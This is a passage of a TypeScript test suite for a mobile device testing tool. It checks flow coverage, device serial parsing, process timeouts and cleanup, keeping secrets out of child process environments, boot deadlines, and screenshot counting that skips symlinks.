  it('demands every flow on every device that ran, each with a screenshot', () => {
    const facts = buildFacts(
      [device(true), { ...device(false, 'ios'), name: 'phone' }],
      [
        { platform: 'android', device: 'd', flow: 'login', result: 'pass', screenshots: 2 },
        { platform: 'android', device: 'd', flow: 'order', result: 'pass', screenshots: 0 },
      ],
      [],
    );
    const coverage = mobileCoverage([{ name: 'login' }, { name: 'order' }, { name: 'refund' }], facts);
    assert.equal(coverage.demanded, 3);
    assert.equal(coverage.covered, 1);
    assert.deepEqual(coverage.untested, ['order [android d]: no screenshot', 'refund [android d]: not run']);
  });
});

describe('mobile: attaching to devices that are already running', () => {
  const devices = [{ name: 'pixel-34' }, { name: 'pixel-33' }];
  it('reads name=serial pairs, one bare serial for a single device, and nothing when unset', () => {
    assert.deepEqual([...attachMap({}, 'android', devices)], []);
    assert.deepEqual(
      [...attachMap({ VGATE_ANDROID_SERIAL: 'pixel-34=emulator-5554, pixel-33=emulator-5556' }, 'android', devices)],
      [
        ['pixel-34', 'emulator-5554'],
        ['pixel-33', 'emulator-5556'],
      ],
    );
    assert.deepEqual(
      [...attachMap({ VGATE_IOS_UDID: 'ABC-123' }, 'ios', [{ name: 'iphone-15' }])],
      [['iphone-15', 'ABC-123']],
    );
  });

  it('refuses a bare serial for several devices, and a name that is not declared', () => {
    assert.throws(
      () => attachMap({ VGATE_ANDROID_SERIAL: 'emulator-5554' }, 'android', devices),
      /use name=serial pairs/,
    );
    assert.throws(
      () => attachMap({ VGATE_ANDROID_SERIAL: 'tablet=emulator-5554' }, 'android', devices),
      /"tablet" is not a declared android device/,
    );
    assert.throws(() => attachMap({ VGATE_ANDROID_SERIAL: 'pixel-34=' }, 'android', devices), /has no serial/);
  });
});

describe('mobile: the default executor', () => {
  it('runs a program, reports a missing one, feeds stdin and stops one that overruns', async () => {
    const dir = temp();
    const script = join(dir, 'tool.sh');
    writeFileSync(script, '#!/bin/sh\ncat\necho "err" >&2\nexit 3\n', { mode: 0o755 });
    const ran = await defaultExecutor.run(script, [], { input: 'hello' });
    assert.deepEqual([ran.code, ran.stdout, ran.stderr.trim(), ran.missing], [3, 'hello', 'err', false]);

    const missing = await defaultExecutor.run(join(dir, 'nope'), []);
    assert.deepEqual([missing.code, missing.missing], [null, true]);

    const slow = await defaultExecutor.run('sleep', ['5'], { timeoutMs: 100 });
    assert.deepEqual([slow.code, slow.timedOut], [null, true]);
  });

  it('never hands the judge secrets to the program it starts, whoever set them', async () => {
    const saved = process.env.VGATE_SIGNING_KEY;
    process.env.VGATE_SIGNING_KEY = 'top-secret';
    try {
      const ran = await defaultExecutor.run('sh', ['-c', 'echo "[$VGATE_SIGNING_KEY][$VGATE_RUNNER_KEY][$KEEP]"'], {
        env: { VGATE_RUNNER_KEY: 'runner', KEEP: 'yes' },
      });
      assert.equal(ran.stdout.trim(), '[][][yes]');
    } finally {
      if (saved === undefined) delete process.env.VGATE_SIGNING_KEY;
      else process.env.VGATE_SIGNING_KEY = saved;
    }
  });

  it('starts a program that outlives the call, with its output in a log file', async () => {
    const dir = temp();
    const logFile = join(dir, 'emulator.log');
    const started = defaultExecutor.start('sh', ['-c', 'echo booted'], { logFile });
    assert.ok(started.pid && started.pid > 0);
    for (let i = 0; i < 50 && !(existsSync(logFile) && readFileSync(logFile, 'utf8').includes('booted')); i++)
      await new Promise((done) => setTimeout(done, 20));
    assert.equal(readFileSync(logFile, 'utf8').trim(), 'booted');
  });

  it('F5: kills the whole process group on timeout, resolves promptly and leaves no background child alive', async () => {
    const dir = temp();
    const pidFile = join(dir, 'pids.txt');
    const started = Date.now();
    const ran = await defaultExecutor.run(
      'bash',
      ['-c', `sleep 30 & echo $! > "${pidFile}"; sleep 30 & echo $! >> "${pidFile}"; wait`],
      { timeoutMs: 300 },
    );
    const elapsed = Date.now() - started;
    assert.equal(ran.timedOut, true);
    assert.equal(ran.code, null);
    assert.ok(elapsed < 3000, `expected resolution near 300ms timeout, took ${elapsed}ms`);
    const pids = readFileSync(pidFile, 'utf8')
      .trim()
      .split('\n')
      .map((s) => Number(s.trim()))
      .filter((n) => Number.isInteger(n) && n > 0);
    assert.equal(pids.length, 2, 'both background sleep processes started');
    const isAlive = (pid: number) => {
      try {
        process.kill(pid, 0);
        return true;
      } catch {
        return false;
      }
    };
    for (let i = 0; i < 30 && pids.some(isAlive); i++) await new Promise((done) => setTimeout(done, 20));
    for (const pid of pids) assert.equal(isAlive(pid), false, `child pid ${pid} should have been terminated`);
  });
});

describe('mobile: F13 wall-clock deadlines and F18 regular-file screenshot counting', () => {
  it('F13: waitBooted, down and bootstatus enforce wall-clock deadlines and clamp adb timeouts to min(15s, time left)', async () => {
    const sdk = temp();
    for (const file of [
      'platform-tools/adb',
      'emulator/emulator',
      'cmdline-tools/latest/bin/avdmanager',
      'cmdline-tools/latest/bin/sdkmanager',
    ]) {
      mkdirSync(join(sdk, file, '..'), { recursive: true });
      writeFileSync(join(sdk, file), '');
    }
    mkdirSync(join(sdk, 'system-images', 'android-34', 'google_apis', 'x86_64'), { recursive: true });
    let clock = 1_000_000;
    const world = new FakeWorld();
    world.androidHome = sdk;
    world.bootAfter = 999;
    const adbGetpropTimeouts: number[] = [];
    const slowExec = {
      run: async (cmd: string, args: string[], opts?: Parameters<typeof world.exec.run>[2]) => {
        if (args.includes('getprop sys.boot_completed')) {
          adbGetpropTimeouts.push(opts?.timeoutMs ?? -1);
          // Simulate a hung adb call that consumes its full timeout.
          clock += opts?.timeoutMs ?? 0;
          return { code: null, stdout: '', stderr: 'timed out', missing: false, timedOut: true };
        }
        return world.exec.run(cmd, args, opts);
      },
      start: (cmd: string, args: string[], opts?: Parameters<typeof world.exec.start>[2]) =>
        world.exec.start(cmd, args, opts),
    };
    const driver = new AndroidDriver(
      driverOptions(slowExec, {
        env: { ANDROID_HOME: sdk, ANDROID_AVD_HOME: join(sdk, 'avd') },
        platform: 'linux',
        arch: 'x64',
        bootTimeoutMs: 25_000,
        pollMs: 2_000,
        now: () => clock,
        sleep: (ms) => {
          clock += ms;
          return Promise.resolve();
        },
        alive: world.alive,
        kill: world.kill,
      }),
    );
    await assert.rejects(
      () =>
        driver.up(
          { name: 'pixel-34', api: 34, profile: 'pixel_7' },
          { service: 'cups', locale: 'en_US', timezone: 'UTC', reportsDir: temp(), log: () => {} },
        ),
      /did not finish booting within 25s/,
    );
    // 25s deadline -> first call gets 15_000, sleep 2_000 -> 8_000 left -> second call gets 8_000, then stops.
    assert.deepEqual(adbGetpropTimeouts, [15_000, 8_000]);

    // iOS bootstatus receives remaining wall-clock time.
    let iosClock = 2_000_000;
    let bootstatusTimeout: number | undefined;
    const iosWorld = new FakeWorld();
    const iosExec = {
      run: async (cmd: string, args: string[], opts?: Parameters<typeof iosWorld.exec.run>[2]) => {
        if (args.includes('boot')) iosClock += 4_000;
        if (args.includes('bootstatus')) bootstatusTimeout = opts?.timeoutMs;
        return iosWorld.exec.run(cmd, args, opts);
      },
      start: (cmd: string, args: string[], opts?: Parameters<typeof iosWorld.exec.start>[2]) =>
        iosWorld.exec.start(cmd, args, opts),
    };
    const iosDriver = new IosDriver(
      driverOptions(iosExec, {
        platform: 'darwin',
        arch: 'arm64',
        bootTimeoutMs: 20_000,
        now: () => iosClock,
        sleep: () => Promise.resolve(),
      }),
    );
    await iosDriver.up(
      { name: 'iphone-15', type: 'iPhone 15' },
      { service: 'cups', locale: 'en_US', timezone: 'UTC', reportsDir: temp(), log: () => {} },
    );
    assert.equal(bootstatusTimeout, 16_000);
  });

  it('F18: countScreenshots counts regular image files only and ignores symlinks', () => {
    const dir = temp();
    const outside = temp();
    writeFileSync(join(outside, 'secret.png'), 'png');
    writeFileSync(join(dir, 'real.png'), 'png');
    symlinkSync(join(outside, 'secret.png'), join(dir, 'linked.png'));
    symlinkSync(outside, join(dir, 'linked-dir'));
    assert.equal(countScreenshots(dir), 1);
  });
});
